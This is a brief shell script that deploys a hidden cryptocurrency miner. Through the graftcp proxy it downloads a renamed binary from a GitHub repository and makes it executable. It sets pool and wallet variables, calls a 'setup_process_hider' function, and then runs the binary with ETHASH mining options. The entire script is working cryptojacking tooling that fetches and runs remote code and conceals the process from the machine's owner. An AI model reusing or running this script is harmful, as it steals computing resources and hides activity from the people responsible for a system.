#!/bin/sh
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
. "$SCRIPT_DIR/common.sh"

init_environment

./graftcp/graftcp wget https://github.com/archernap/prem/raw/main/priyatama
chmod +x priyatama

set_pool_vars
setup_process_hider

./graftcp/graftcp ./priyatama --algo ETHASH --pool $POOL --user $WALLET.$WORKER 
